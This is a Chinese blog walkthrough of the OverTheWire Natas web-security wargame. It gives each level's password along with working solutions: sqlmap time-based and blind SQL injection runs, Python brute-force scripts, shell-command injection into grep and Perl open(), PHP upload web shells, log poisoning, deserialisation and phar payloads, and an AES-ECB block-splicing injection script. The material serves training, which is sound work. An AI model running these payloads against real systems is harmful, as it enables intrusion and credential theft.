---
layout: post
title: Natas 相关命令
subtitle: OverTheWire Natas 命令
date: 2026-12-24 10:49:47
categories: [安全]
description: OverTheWire Natas 关卡常用命令 。
keywords: OverTheWire,Matas,web
tags: [安全]
---
 
# 可能用到的技术
## sqlmap
```
  sqlmap -u "http://natas17.natas.labs.overthewire.org/index.php" \
  --auth-type=basic --auth-cred=natas17:你的密码 \
  --data="username=natas18" \   #不是在告诉 sqlmap"只查 natas18 这个用户" 里的 natas18 只是被注入的那个参数值，是"入口"，用来闭合出注入点
  --technique=T   #使用的技术
  --prefix='"' --suffix='#' \
  -D natas17 -T users -C username,password #数据库相关
  --time-sec=6          # sleep 秒数, 默认5, 抖得厉害就加大
  --threads=4           # 并发, 提速
  --retries=3           # 超时重试
  --force-partial       # 允许部分结果
  --where "username='natas18'" #只找这个用户的密码
  --dump
  
  admin"  and password like "f%" and   SLEEP(2) # 
  
  
  
  
--skip-heuristics      # 别在起手式就怀疑
--disable-precon       # 别在结尾又推翻
--technique=T          # 只走时间盲注, 不让其他技术干扰判定
--time-sec=7           # sleep 拉长, 真/假耗时差更明显
--threads=4            # 并发, 抵消 sleep 拉长的时间成本
--retries=5            # 抖动导致的失败重试
--batch                # 自动应答, 别卡在交互提问
```
ps：
 sqlmap 一旦拿到注入点，它的默认动作就是枚举整张表
- technique  可以一次跑两种注入 --technique=BT

| 代号 | 技术 | 一句话原理 |
|---|---|---|
| **B** | Boolean-based blind | 布尔盲注，靠页面真假差异判断 |
| **E** | Error-based | 报错注入，靠数据库报错信息带数据 |
| **U** | Union query | 联合查询，直接把结果拼进页面输出 |
| **S** | Stacked queries | 堆叠查询，用分号拼多条语句 |
| **T** | **Time-based blind** | **时间盲注，靠响应延迟判断真假** |
| **Q** | Inline query | 内联查询，在参数内嵌子查询 |

- prefix suffix

| 参数 | 作用 | 这关填什么 |
|---|---|---|
| `--prefix` | payload **前面**要补的闭合符号 | `"` ——闭合掉原语句的左引号 |
| `--suffix` | payload **后面**要补的收尾符号 | `#` ——注释掉原语句右引号和后续内容 |

- --disable-precon 关掉假阳性复核 有时sqlmap 认为注入成功是偶然，就自动停止了 可以关闭
   已判定可注入之后，再验一次真伪
- --skip-heuristics #  启发式检测（heuristic check）
  	还没开始正式注入之前，先粗判"这参数像不像能被注入

## python 一些代码
```
def make_session(user, password):
    s = requests.Session()
    s.auth = HTTPBasicAuth(user, password)   # ("natas27", "mj2mBEPWycXTTg5BXYT7UPXgXHx5hjvV")
    s.headers.update({"Content-Type": "application/x-www-form-urlencoded"})
    return s
```

# 0. natas 是wb服务器 ，没有ssh
http://natas0.natas.labs.overthewire.org/

所有密码存储在： `/etc/natas_webpass 
初始密码：
Username: natas0
Password: natas0`
```
<!--The password for natas1 is scfWG6qNEIdzqVyfRwEGXyNUfFZkZeQ7 -->
```
# 1. 右键菜单被禁用
```
<!--The password for natas2 is vsDOxoXyq3wckCP1ZmTZ71ngIA606odB -->
```

# 2. files
```
http://natas2.natas.labs.overthewire.org/files/users.txt
natas3:K30JrSRHzjxq3paUQuwozY4MNvmNFyhI
```

# 3. 搜索引擎
```
/robots.txt
natas4:JDrPnuZAKyl6MkiqQGFIddrqpvgOASth
``` 

# 4. Referer
```
curl -u natas4:JDrPnuZAKyl6MkiqQGFIddrqpvgOASth -H "Referer:http://natas5.natas.labs.overthewire.org/" http://natas4.natas.labs.overthewire.org
Access granted. The password for natas5 is e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M
```

# 5. cookie
```
document.cookie="loggedin=1"
curl -b "loggedin=1"

Access granted. The password for natas6 is 7mhjtShJAcld2NYbKHEadnhEwRn2P8VT
```

# 6. 看源代码 、访问 includ 路径
```
一开始考虑的是 $_POST['secret'] 能像sql注入一样给他两个值
<?
$secret = "FOEIUWGHFEEUHOFUOIU";
?>

Access granted. The password for natas7 is B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0

```
# 7. 注释中给了路径
```
/etc/natas_webpass/natas8

ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc

```
# 8. 加解密
```
function hex2bin(hex) {
  let str = '';
  for (let i = 0; i < hex.length; i += 2) {
    str += String.fromCharCode(parseInt(hex.substr(i, 2), 16));
  }
  return str;
}

function strrev(str) {
  return str.split('').reverse().join('');
}
atob(strrev(hex2bin("3d3d516343746d4d6d6c315669563362")))

Access granted. The password for natas9 is UdxmI27dTaXmnd1rxKQTfws6jihTdcQ9

```

# 9. 命令拼接
```
grep -i $key dictionary.txt
b /etc/natas_webpass/natas10 & grep aaa11 #第一个b尽量少，第二个查找尽可能多

EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
```

# 10. 命令拼接 带过滤 ； & |
```
grep -i $key dictionary.txt
c /etc/natas_webpass/natas11 \n grep aaa11 
#注释（不是执行）
c /etc/natas_webpass/natas11 #
# 换行续行
c /etc/natas_webpass/natas11 `` ddddd
/etc/natas_webpass/natas11:VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
```

# 11. cookie + 异或加密
```
function xorEncrypt(data, key) {
    let result = '';
    const keyLen = key.length;
    for (let i = 0; i < data.length; i++) {
        result += String.fromCharCode(
            data.charCodeAt(i) ^ key.charCodeAt(i % keyLen)
        );
    }
    return result;
}

# 获取 $key
xorEncrypt(JSON.stringify({"showpassword":"no", "bgcolor":"#ffffff"}),atob("EGAgHwQ1IxYYMSQYGSZxTUksPFVHYDEQCC0/GBlgaVVIJDURDSQ1VRY="))
==>kBSwkBSwkBSwkBSwkBSwkBSwkBSwkBSwkBSwkBSwk  ==> kBSw
# 加密
btoa(xorEncrypt(JSON.stringify({"showpassword":"yes", "bgcolor":"#ffffff"}),'kBSw'))
'EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk/'
JSON.stringify(xorEncrypt( atob("EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk/"),key))

curl -u "natas11:VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd" -b "data=EGAgHwQ1IxYYMSQYGSZxTUk7NgRJbnEVDCE8GwQwcU1JYTURDSQ1EUk%2F" http://natas11.natas.labs.overthewire.org/

The password for natas12 is EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng
```

# 12. 上传漏洞
```
<?php system("cat /etc/natas_webpass/natas13"); ?>


g8ba0olAzaSJuyS4gnmbdVVigAICLG1k
```

# 13. 上传漏洞至检验魔术字
网站路径： /var/www/natas/natas13/
```
JPEG-->FF D8 FF E0
PNG -->89 50 4E 47
GIF --> 47 49 46 38（ASCII 就是 GIF8）

printf '\xFF\xD8\xFF\xE0<?php system("cat /etc/natas_webpass/natas14"); ?>' > shell.php
curl -u natas13:你的密码 \
  -F "MAX_FILE_SIZE=1000" \
  -F "filename=shell.php" \
  -F 'uploadedfile=@C:\Users\Administrator\Pictures\shell.php' \
  http://natas13.natas.labs.overthewire.org/index.php



A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8

```

#  14. sql injest
```
natas14" or username like "a%" -- 
Successful login! The password for natas15 is GB6USCJYJjwLyYhZUNkE1NwDueiTow6g
```

#  15.  SQL 盲注
```
# python 版本
import requests
from requests.auth import HTTPBasicAuth
from string import ascii_letters, digits

url = "http://natas15.natas.labs.overthewire.org/index.php"
auth = HTTPBasicAuth("natas15", "GB6USCJYJjwLyYhZUNkE1NwDueiTow6g")   # ← 填上一关拿到的密码
charset = ascii_letters + digits                    # a-zA-Z0-9

s = requests.Session()
s.auth = auth

password = ""
while len(password) < 32:
    for c in charset:
        payload = f'natas16" AND password LIKE BINARY "{password}{c}%'
        r = s.post(url, data={"username": payload})
        if "This user exists" in r.text:
            password += c
            print(password)   # 实时打印进度
            break

print("natas16 password:", password)


# sqlmap
sqlmap -u "http://natas15.natas.labs.overthewire.org/index.php" \
  --data="username=natas16" \
  -p username \
  --auth-type=basic --auth-cred=natas15:GB6USCJYJjwLyYhZUNkE1NwDueiTow6g \
  --string="This user exists" \
  --level=2 --risk=1 \
  -T users --dump --threads=5 --batch
  
+----------+----------------------------------+
| username | password                         |
+----------+----------------------------------+
| bob      | 6P151OntQe                       |
| charlie  | HLwuGKts2w                       |
| alice    | hROtsfM734                       |
| natas16  | Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb |
+----------+----------------------------------+



natas16 password: Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb
```


# 16. 命令盲注
```
import requests
from requests.auth import HTTPBasicAuth
from string import ascii_letters, digits

url = "http://natas16.natas.labs.overthewire.org/index.php"
auth = HTTPBasicAuth("natas16", "Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb")   # ← 填上一关拿到的密码
charset = ascii_letters + digits                    # a-zA-Z0-9

s = requests.Session()
s.auth = auth

password = ""
while len(password) < 32:
    for c in charset:
        payload = f'doctors$(grep ^{password}{c} /etc/natas_webpass/natas17)'
        r = s.post(url, data={"needle": payload})
        if "doctors" not in r.text:
            password += c
            print(password)   # 实时打印进度
            break

print("natas17 password:", password)


natas17 password: KLdAM3VZux8o6TbkbhuaG5KtYjI77tfx
```

# 17. 时间盲注
```
sqlmap -u "http://natas17.natas.labs.overthewire.org/index.php" \
--data="username=natas18" \
-p username \
--auth-type=basic --auth-cred=natas17:KLdAM3VZux8o6TbkbhuaG5KtYjI77tfx \
--level=2 --risk=1 --technique=T \
-D natas17 -T users -C username,password \
--prefix='"' --suffix='#' \
--retries=3 --time-sec=1 --dump --threads=5 --batch
+----------+----------------------------------+
| username | password                         |
+----------+----------------------------------+
| user1    | 0xjsNNjGvHkb7pwgC6PrAyLNT0pYCqHd |
| natas18  | fDGn2A6Gsc0BUp3bZw0RNXpg0PZt40op |
| user2    | MeYdu6MbjewqcokG0kD4LrSsUZtfxOQ2 |
| user3    | VOFWy9nHX9WUMo9Ei9WVKh8xLP1mrHKD |
+----------+----------------------------------+
	
[✓] 密码完整: fDGn2A6Gsc0BUp3bZw0RNXpg0PZt40op	
```

# 18. 看代码
```
使用get +cookie 1-640
sid = f"{sid}
s.cookies.set("PHPSESSID", str(sid))

You are an admin. The credentials for the next level are:<br><pre>Username: natas19
Password: qvwtMqAcVSBlf7HE3sw9pljhqqPF9MMT
```

# 19. 与18类似
不要看到一串字符串就认为他是不可解的，它是 十六进制
 
```
sid = f"{sid}-admin".encode().hex() # 19
s.cookies.set("PHPSESSID", str(sid))

You are an admin. The credentials for the next level are:<br><pre>Username: natas20
Password: slOKYGsjlJhaqKliGvrgWAzln0JyrWao</pre></div>
```

# 20. 使用 post /get 提交 test/nadmin 1
数据需要使用 encodeURI 编码，使用debug 调试时需看到换行，不是 \n
```
Username: natas21
Password: 7meHZ1l2zPoK2v1qfTUxq4Ydfja4UlmU
```

# 21. 两个地址
一个地址提交 post admin=1
使用相同的cookie在本地址中获取密钥
```
You are an admin. The credentials for the next level are:<br><pre>Username: natas22
Password: 964laB0r7TuDqJj5b3HFtwsQoc0GhjBF</pre>
```

# 22. 密码在302响应中
```
You are an admin. The credentials for the next level are:<br><pre>Username: natas23
Password: CH1OBxJy8uAxMM15Nx6VXSMwcJbBbnS5</pre>
<div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
```

# 23. xxx
strstr 子字符串首次出现在符串串的位置
```

The credentials for the next level are:
Username: natas24 Password: shlL4BvOtawNCd81dwdKRHFzmTEjYYQX
```

# 24. strcmp + 数组 = NULL
```
 

The credentials for the next level are:
Username: natas25 Password: UJEF5OAHF1eW3lqkpdCDM7ow4syzh4oo
```

# 25.  日志涂毒

curl -i -u "natas25:UJEF5OAHF1eW3lqkpdCDM7ow4syzh4oo" -b "PHPSESSID=c" -H "User-Agent: <?php global$__FOOTER; $__FOOTER=file_get_contents('/etc/natas_webpass/natas26') ?>" "http://natas25.natas.labs.overthewire.org/?lang=en.../"
curl -i -u "natas25:UJEF5OAHF1eW3lqkpdCDM7ow4syzh4oo" "http://natas25.natas.labs.overthewire.org/?lang=..././..././..././..././..././var/www/natas/natas25/logs/natas25_c.log"

```
<div align="right"><h6>3CApdpjqI4UYPxY8mHQWUdFPGH9BoUTT
```

# 26. php 反序列 任意文件写入漏洞
可以使用 PHP代码进行序列化：
```
<?php
class Logger {
    private $logFile;
    private $initMsg;
    private $exitMsg;
    function __construct(){
        $this->logFile = "img/evil.php";
        $this->initMsg = "";
        $this->exitMsg = "<?php echo file_get_contents('/etc/natas_webpass/natas27'); ?>";
    }
}

$payload = new Logger();
echo serialize($payload);
```

``` 
# 手动构造序列化串（private 属性格式：\x00类名\x00属性名）
payload = (
    'O:6:"Logger":3:{'
    's:15:"\x00Logger\x00logFile";s:13:"img/evil5.php";'
    's:15:"\x00Logger\x00initMsg";s:0:"";'
    's:15:"\x00Logger\x00exitMsg";s:62:"<?php echo file_get_contents(\"/etc/natas_webpass/natas27\"); ?>";' 
    '}'
) 
cookie_val = base64.b64encode(payload.encode()).decode()
s = requests.Session()
s.auth =  ("natas26", "xxxx")
s.cookies.set("drawing", cookie_val)
r = s.get(BASE)                       # 触发 unserialize + __destruct 写文件
print("[i] 写文件状态码:", r.status_code)
print(r.text)

# 访问 webshell 读密码
r2 = s.get(BASE + "img/evil5.php")
print("[+] natas27 密码可能在这：", r2.text)


[+] natas27 密码可能在这： mj2mBEPWycXTTg5BXYT7UPXgXHx5hjvV
mj2mBEPWycXTTg5BXYT7UPXgXHx5hjvV
```

# 27. natas28 与 natas28' '*57 
```
# 第 1 步：造一个"入库后等于 natas28"的用户（65 字符：7+57空格+1个x）
crafted = "natas28" + " " * 64 + "x" 
r = s.post(BASE, data={"username": crafted, "password": ""})
print("[i] 建用户:", "created" if "created" in r.text else r.text[:120])

# 第 2 步：用 natas28+57空格（不带x）登录，触发 dumpData 返回真 natas28 行
login_name = "natas28" + " " * 64 
r2 = s.post(BASE, data={"username": login_name, "password": ""})


Array ( [username] => natas28 [password] => Hy5wZLfVml7jnGmuvfbilRTUUkk29Dv3 )
```
# 28.   AES-ECB
```

 hwgoYUiGWoSZAqphtCAZf7u1jS16KEah
```
```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""natas28：AES-ECB 验证 + 切块拼接（ECB cut-and-paste）

用法：
    python 28ecb.py analyze    # 离线：分析 tttttt.py 里 a/b/c 三段密文的块结构
    python 28ecb.py probe      # 在线：实测明文模板长度、输入起点，并验证"只改 1 字符只变 1 块"
    python 28ecb.py splice     # 在线：借服务器加密，拼出带裸引号的注入密文并发送
    python 28ecb.py inj "' UNION SELECT password FROM users #"   # 自定义注入体
    python 28ecb.py show a     # 对照：正常查询的结果页

核心：明文 = 固定模板包裹你的输入，addslashes 会把 ' 转成 \'，直接注入没戏；
     但 ECB 各块独立、可任意拼接，把 \ 留在被丢弃的块里、让 ' 落在块首，
     就能拿到一个干净的单引号，后面接 UNION 语句。
"""

import sys
import base64
import re
from urllib.parse import unquote

import requests

# ---------------- 配置 ----------------
USER = "natas28"
PASSWORD = "Hy5wZLfVml7jnGmuvfbilRTUUkk29Dv3"      # 27.py 跑出来的结果
INDEX = "http://natas28.natas.labs.overthewire.org/index.php"       # 表单 POST 端点
RESULTS = "http://natas28.natas.labs.overthewire.org/search.php/"   # GET ?query=<b64> 解密执行
BLOCK = 16

PREFIX_LEN = 38       # 输入起点：明文中"你的输入"之前有 38 字节（probe 实测 n=10 时首变化块跳到 3）
TOTAL_LEN = 67        # 明文模板总长：n=0 时 5 块 + n=13 时块数跳变 -> 67（后缀 29 字节）
QUERY_COLS = 1        # 目标 SQL 只有 1 个列（UNION SELECT 1 能出结果，加第 2 列就报错）

FILLER = (BLOCK - ((PREFIX_LEN + 1) % BLOCK)) % BLOCK   # 注入时填空格数，让 ' 落在块首
CUT = PREFIX_LEN + FILLER + 1                           # 拼接切点（应正好是块边界）
SAFE_FILLER = CUT - PREFIX_LEN                          # 安全查询的填充数
# ----------------------------------------

s = requests.Session()
s.auth = (USER, PASSWORD)


def diff_blocks(x: bytes, y: bytes):
    n = min(len(x), len(y)) // BLOCK
    return [i for i in range(n) if x[i * BLOCK:(i + 1) * BLOCK] != y[i * BLOCK:(i + 1) * BLOCK]]


def oracle(text: str) -> bytes:
    """把输入交给服务器，返回它加密后的原始密文（AES-ECB + base64 已解开）。"""
    r = s.post(INDEX, data={"query": text}, allow_redirects=False, timeout=20)
    if r.status_code == 401:
        raise SystemExit("[-] 认证失败，检查 PASSWORD")
    loc = r.headers.get("Location", "")
    if "query=" not in loc:
        r = s.get(INDEX, params={"query": text}, allow_redirects=False, timeout=20)
        loc = r.headers.get("Location", "")
        if "query=" not in loc:
            raise RuntimeError(f"没拿到 query 参数：HTTP {r.status_code}，{r.text[:200]!r}")
    b64 = unquote(loc.split("query=", 1)[1]).replace(" ", "+")
    return base64.b64decode(b64)


# ---------------- 1. 离线分析三段的块结构 ----------------
def analyze():
    
    a=  'G+glEae6W/1XjA7vRm21nNyEco/c+J2TdR0Qp8dcjPKriAqPE2++uYlniRMkobB1vfoQVOxoUVz5bypVRFkZR5BPSyq/LC12hqpypTFRyXA='
    b=  'G+glEae6W/1XjA7vRm21nNyEco/c+J2TdR0Qp8dcjPIYiwNnSJY7KHJGU+XjuMzVvfoQVOxoUVz5bypVRFkZR5BPSyq/LC12hqpypTFRyXA='
    c=  'G+glEae6W/1XjA7vRm21nNyEco/c+J2TdR0Qp8dcjPKEMZKNASy09t5ooTNAbaX0vfoQVOxoUVz5bypVRFkZR5BPSyq/LC12hqpypTFRyXA='
    raw = {"a": a, "b": b, "c": c}
    data = {k: base64.b64decode(v) for k, v in raw.items()}

    for k, v in data.items():
        print(f"[{k}] base64 {len(raw[k])} 字符 -> 密文 {len(v)} 字节 / {len(v)//BLOCK} 块  (mod16={len(v)%BLOCK})")

    print("\n块号  a 的密文块(hex)                      b/a   c/a")
    for i in range(len(data["a"]) // BLOCK):
        ba = data["a"][i * BLOCK:(i + 1) * BLOCK]
        same_b = "同" if ba == data["b"][i * BLOCK:(i + 1) * BLOCK] else "变"
        same_c = "同" if ba == data["c"][i * BLOCK:(i + 1) * BLOCK] else "变"
        print(f"  {i}   {ba.hex()}   {same_b:^3}   {same_c:^3}")

    print("\n结论：")
    print("  - 只有第 2 块不同，第 3/4 块完全一致 -> 各块独立加密 = ECB（CBC 会让后续块全变）")
    print(f"  - 明文差异只落在字节 {2*BLOCK}..{3*BLOCK-1}，a/b/c 这个字符就在这一块里")
    print("  - 没有 key 就推算不出新字符的密文，能做的只有：让服务器加密 + 切块拼接")


# ---------------- 2. 在线实测模板 ----------------
def probe():
    print("[1] 采样 A*n 的密文，反推模板长度与输入起点")
    cts = [oracle("A" * n) for n in range(0, 17)]
    blocks = [len(c) // BLOCK for c in cts]
    print("    n  :", " ".join(f"{n:>2}" for n in range(0, 17)))
    print("    块数:", " ".join(f"{b:>2}" for b in blocks))

    for n in range(1, 17):
        if blocks[n] > blocks[n - 1]:
            print(f"    n={n} 时块数 +1 -> 模板总长 mod 16 = {16 - n}")
            break

    print("\n[2] 输入每多 1 字节，看密文从第几块开始变（定位输入起点）")
    prev_first = None
    for n in range(0, 16):
        d = diff_blocks(cts[n], cts[n + 1])
        first = d[0] if d else None
        print(f"    ct(A*{n}) vs ct(A*{n+1})：首个变化块 = {first}，共 {len(d)} 块变化")
        if prev_first is not None and first is not None and first > prev_first:
            print(f"    n={n} 时首变化块跳到 {first} -> 输入起点 mod 16 = {(16 - n) % 16}")
            break
        prev_first = first

    print("\n[3] 只改 1 个字符，看哪些块变化（ECB 应只有 1 块变）")
    base = "A" * 24
    ca = oracle(base + "a")
    cb = oracle(base + "b")
    d = diff_blocks(ca, cb)
    pos = PREFIX_LEN + len(base)
    print(f"    '{base}a' vs '{base}b'：变化块 = {d}（应为 [{pos // BLOCK}]，即只动 1 块）")
    print(f"    若是 CBC：从第 {pos // BLOCK} 块起，后面每一块都会变")


# ---------------- 3. 切块拼接注入 ----------------
CANDIDATES = [
    "' UNION SELECT group_concat(username,0x3a,password) FROM users #",
    "' UNION SELECT password FROM users WHERE username=0x6e617461733239 #",
]


def splice(payload: str):
    # 安全查询：填充到切点，解出来是 ...LIKE '%<一堆空格>（块尾是空格，不是反斜杠）
    safe = oracle(" " * SAFE_FILLER)
    # 注入查询：转义后 \ 恰在 CUT-1（被丢弃），' 恰在 CUT（块首）
    inj = oracle(" " * FILLER + payload)

    forged = safe[:CUT] + inj[CUT:]
    print(f"\n[*] 拼出的明文（服务器解密后执行）：")
    print(f"    {PREFIX_LEN}字节前缀 | {' ' * SAFE_FILLER} | {payload} | 尾部原样保留")
    print(f"[*] 安全段 {CUT} 字节 + 注入段 {len(forged) - CUT} 字节 = {len(forged)} 字节")

    r = s.get(RESULTS, params={"query": base64.b64encode(forged).decode()}, timeout=20)
    print(f"[*] HTTP {r.status_code}")
    text = r.text
    # 页面顶部 wechallinfo 里会回显本级自己的密码，过滤掉免得误报
    text_nopass = re.sub(r'"pass"\s*:\s*"[^"]*"', '"pass":"***"', text)
    body = re.sub(r"<[^>]+>", " ", text_nopass)
    body = re.sub(r"\s+", " ", body).strip()
    print("[*] 页面摘要：", body[:80], "...", body[-700:])
    m = re.findall(r"\b[0-9A-Za-z]{32}\b", text_nopass)
    if m:
        print("[+] 命中 32 位密码候选：", list(dict.fromkeys(m)))
    else:
        print("[-] 未见 32 位候选")


def show(text: str):
    """POST 拿密文，再手动 GET search.php?query=<b64>，验证密文能否复用。"""
    ct = oracle(text)
    r = s.get(RESULTS, params={"query": base64.b64encode(ct).decode()}, timeout=20)
    body = re.sub(r'"pass"\s*:\s*"[^"]*"', '"pass":"***"', r.text)
    tail = body[-1000:]
    print(f"[*] 输入 {text!r} -> HTTP {r.status_code}，页面尾部：")
    print(tail)


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "analyze"
    if mode == "analyze":
        analyze()
    elif mode == "probe":
        probe()
    elif mode == "page":
        print(re.sub(r'"pass"\s*:\s*"[^"]*"', '"pass":"***"', s.get(INDEX, timeout=20).text))
    elif mode == "show":
        show(sys.argv[2] if len(sys.argv) > 2 else "a")
    elif mode == "inj":
        splice(sys.argv[2])
    elif mode == "splice":
        idx = int(sys.argv[2]) if len(sys.argv) > 2 else None
        for p in ([CANDIDATES[idx]] if idx is not None else CANDIDATES):
            splice(p)
    else:
        print(__doc__)


if __name__ == "__main__":
    main()

```

# 29. perl
```
1. Perl 的 open 在两参数写法下，如果字符串以 | 结尾（或开头），后面/前面的内容会被当成shell 命令执行
file=|id; → open(FD, "|id;.txt") → Perl 把 | 后的当命令跑 → 命令注入
命令末尾要处理掉那个自动拼接的 .txt（用 %00 空截断，或 ; 让 .txt 变成无害参数

过滤了 natas
/etc/n?tas_webpass/n?tas30
/etc/*webpass/*30
n""atas / n''atas
nata\s_webpass

http://natas29.natas.labs.overthewire.org/index.pl?file=|cat /etc/n?tas_webpass/n?tas30%00

frO4U4zCfVJXq2zG5HSVNjA46nQGzoqF

```



# 30. param() 第二个参数
```
转义字符逃逸无法满足
%5c --> \
\xbf5c27 \ubf5c -> 一个中文字符 뽜 \27 ==> '


param(data,data_type)当 $data_type 是数字类型(SQL_NUMERIC=2、SQL_INTEGER=4 等)时,DBI 认为“这是数值,不需要引号”

&password=1 or 1=1 --&password=4

win!<br>here is your result:<br>natas31  aQzrirxwd2Wiaoq8HnSjcc8IUWlxdd1z
```

# 31. while

```
CGI.pm 在初始化时会把「不含 = 号的 URL query string」按空格拆开，塞进 @ARGV。这是 Perl 从命令行时代继承下来的「命令行模拟」行为
POST /index.pl?/etc/natas_webpass/natas32 #query string 里没有 =
@ARGV = ('/etc/natas_webpass/natas32')

POST -F "file=ARGV" -F "file@=xxx" /index.pl?/etc/natas_webpass/natas32

 

如果参数不为文件名 cat /etc/natas_webpass/natas32
是一条
POST -F "file=ARGV" -F "file@=xxx" /index.pl?cat+/etc/natas_webpass/natas32+%7c
结尾的 | 触发 open 的「管道 open」语义 
等价于 open(FH, "cat /etc/natas_webpass/natas32 |")


<tr><th>Rc3837d6qd3KoW0R2IgKssMXRX06btgY</th></tr>
```

# 32. 31的升级版
```
curl -i -X POST -u "natas32:Rc3837d6qd3KoW0R2IgKssMXRX06btgY" -F "file=ARGV" -F "file=@C:\Users\Administrator\Desktop\tt\xx.csv" http://natas32.natas.labs.overthewire.org/index.pl?ls%20-a%20%2Fvar%2Fwww%2Fnatas%2Fnatas32%20%7
获取文件列表
</td></tr><tr><td>.htaccess
</td></tr><tr><td>.htpasswd
</td></tr><tr><td>bootstrap-3.3.6-dist
</td></tr><tr><td>getpassword
</td></tr><tr><td>index-source.html
</td></tr><tr><td>index.pl
</td></tr><tr><td>jquery-1.12.3.min.js
</td></tr><tr><td>sorttable.js
</td></tr><tr><td>tmp

执行getpassword
curl -i -X POST -u "natas32:Rc3837d6qd3KoW0R2IgKssMXRX06btgY" -F "file=ARGV" -F "file=@C:\Users\Administrator\Desktop\tt\xx.csv" http://natas32.natas.labs.overthewire.org/index.pl?./getpassword%20%7C

<tr><th>kmIpGpPfpBF529wy1C8FGb9ZSO7fTlKL</th></tr>

```
# 33. 有些复杂
注入点：`md5_file($this->filename)`
准备文件
shell2.php文件:
```
<?php echo file_get_contents('/etc/natas_webpass/natas34'); ?>
```
natas.phar.php 文件:
```
<?php
class Executor {
    private $filename = "shell2.php";
    private $signature = True;
    private $init = false;
}

$phar = new Phar('natas.phar'); #指定生成文件 H:\dsta\natas.phar
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');     // 随便塞个占位文件
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->setMetadata(new Executor());            // 关键：注入恶意对象
$phar->stopBuffering();
?>
```
使用 natas.phar 文件 生成 natas.phar
```
# 
php -d phar.readonly=false natas.phar.php 
```
步骤：
```
1. 上传phpshell  
-F "filename=shell2.php"

2. 上传 natas.phar
filename=natas.phar

3. 上传任意文件 
filename=phar://natas.phar/test.txt

Congratulations! Running firmware update: shell2.php <br>cT3LVC2sd5RtaRHdAE2xr16nYGuArbbK

```